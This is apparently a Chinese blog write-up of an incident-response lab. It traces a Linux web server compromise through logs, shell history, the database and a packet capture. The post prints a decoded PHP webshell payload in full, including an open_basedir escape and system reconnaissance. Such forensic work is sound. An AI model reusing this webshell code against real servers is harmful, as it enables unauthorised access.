+++
date = '2026-12-13T18:26:57+08:00'
draft = false
title = '应急响应-知攻善防linux2'
+++

好的解题文章：https://developer.cloud.tencent.com/article/2486814

![image-20261213154759605](image-20261213154759605.png)

在这个靶机 我选择使用mobaxterm来进行远程ssh登录连接 进行复现应急响应过程

登录账号密码：
root / Inch@957821.

## 过关要求

![image-20261213155159579](image-20261213155159579.png)

攻击者IP 

攻击者修改的管理员密码（明文）

提交第一次Webshell的连接url

数据包flag1

攻击者使用的后续上传的木马文件名称

攻击者隐藏的flag2

隐藏的flag3

### 攻击者ip

看到这个ip查找，linux就去latsb / last 去查找失败/成功登陆的日志

![image-20261213162436998](image-20261213162436998.png)

很明显感觉就是这个 192.168.20.1

### 攻击者修改的管理员密码（明文）

我想到的就是去查找history历史记录，意外发现攻击者留下的flag3

![image-20261213162925723](image-20261213162925723.png)

去查找攻击者修改的管理员密码 应该是要去查找修改的什么web程序的管理员密码 ，所以需要去查看linux靶机上运行的程序

```
netstat -pantolu
```

![image-20261213163800330](image-20261213163800330.png)

程序运行了mysql数据库 ，随后在www/wwwroot/127.0.0.1/lib目录下找到了web网站目录的phpmyadmin的连接密码

![image-20261213164738421](image-20261213164738421.png)

5Sx8mK5ieyLPb84m  去连接上数据库看看

![屏幕截图 2026-12-13 170727](屏幕截图 2026-12-13 170727.png)

通过时间戳 以及 注册up看到 这个是本机回环ip注册的 应该是攻击者留下的后门

f6f6eb5ace977d7e114377cc7098b7e md5解密 **`Network@2020`**

### 第一次Webshell的连接url 以及连接密码

对数据包q.pcapng 这个包下载下来使用wireshark进行hhtp过滤

![image-20261213173805890](image-20261213173805890.png)

可以看到http请求路径要不就是  /version2.php   要不就是 /index.php?user-app-register

跟踪post请求包，拿到报文，然后去http解码

![image-20261213174054964](image-20261213174054964.png)

```php
Network2020 = @ini_set("display_errors", "0");
@set_time_limit(0);

$opdir = @ini_get("open_basedir");
if ($opdir) {
    $ocwd = dirname($_SERVER["SCRIPT_FILENAME"]);
    $oparr = preg_split(base64_decode("Lzt8Oi8="), $opdir);
    @array_push($oparr, $ocwd, sys_get_temp_dir());
    foreach ($oparr as $item) {
        if (!@is_writable($item)) {
            continue;
        }
        ;
        $tmdir = $item . "/.fd491f470fb7";
        @mkdir($tmdir);
        if (!@file_exists($tmdir)) {
            continue;
        }
        $tmdir = realpath($tmdir);
        @chdir($tmdir);
        @ini_set("open_basedir", "..");
        $cntarr = @preg_split("/\\\\|\//", $tmdir);
        for ($i = 0; $i < sizeof($cntarr); $i++) {
            @chdir("..");
        }
        ;
        @ini_set("open_basedir", "/");
        @rmdir($tmdir);
        break;
    }
    ;
}
;
;

function asenc($out)
{
    return $out;
}
;

function asoutput()
{
    $output = ob_get_contents();
    ob_end_clean();
    echo "4a0c" . "dc70";
    echo @asenc($output);
    echo "db6" . "da5";
}

ob_start();
try {
    $D = dirname($_SERVER["SCRIPT_FILENAME"]);
    if ($D == "")
        $D = dirname($_SERVER["PATH_TRANSLATED"]);
    $R = "{$D}\t";
    if (substr($D, 0, 1) != "/") {
        foreach (range("C", "Z") as $L)
            if (is_dir("{$L}:"))
                $R .= "{$L}:";
    } else {
        $R .= "/";
    }
    $R .= "\t";
    $u = (function_exists("posix_getegid")) ? @posix_getpwuid(@posix_geteuid()) : "";
    $s = ($u) ? $u["name"] : @get_current_user();
    $R .= php_uname();
    $R .= "\t{$s}";
    echo $R;
    ;
} catch (Exception $e) {
    echo "ERROR://" . $e->getMessage();
}
;
asoutput();
die();
```

这个就是php的webshell

**这里的webshell的链接URL即为——/index.php?user-app-register**

连接密码这块

![image-20261213175954712](image-20261213175954712.png)

左边的netweok2020是post请求提交的表单名称，后面的内容是php代码 

### 数据包flag1

这一个就是要对数据包进行分析 找到flag1

在wireshark过滤中输入条件`http.request.uri contains "flag1"`

![屏幕截图 2026-12-13 180209](屏幕截图 2026-12-13 180209.png)

flag1{Network@_2020_Hack}

### 攻击者使用的后续上传的木马文件名称

通过数据包很明显能看到后续的http访问变成了/version2.php

![image-20261213180515814](image-20261213180515814.png)

对最后一个/index.php?user-app-register进行跟踪

![image-20261213181049704](image-20261213181049704.png)

通过url解码这个包就是进行了webshell写入

![image-20261213181243794](image-20261213181243794.png)

写入了version2.php 这个压缩包进去，所以这个是后面的webshell后门文件入口

### 攻击者隐藏的flag2

在wireshark搜索flag2 没找到包 ，应该是操作系统层面的操作了，这个没在history里面找到，但是历史有对文件编辑的操作

通过find命令去查找历史的文件编辑，哪些文件编辑了

```
find / -name "mpnotify.php" 2>/dev/null
find / -name "alinotify.php" 2>/dev/null
```

或者是 直接去grep去匹配关键字在文件里面

```
grep -n 'flag' /www/wwwroot/127.0.0.1/.api/alinotify.php
```

flag{bL5Frin6JVwVw7tJBdqXlHCMVpAenXI9In9}

### 攻击者隐藏的flag3

这个在之前的linux命令 history就已经找到了 

flag3 = flag{5LourqoFt5d2zyOVUoVPJbOmeVmoKgcy6OZ}

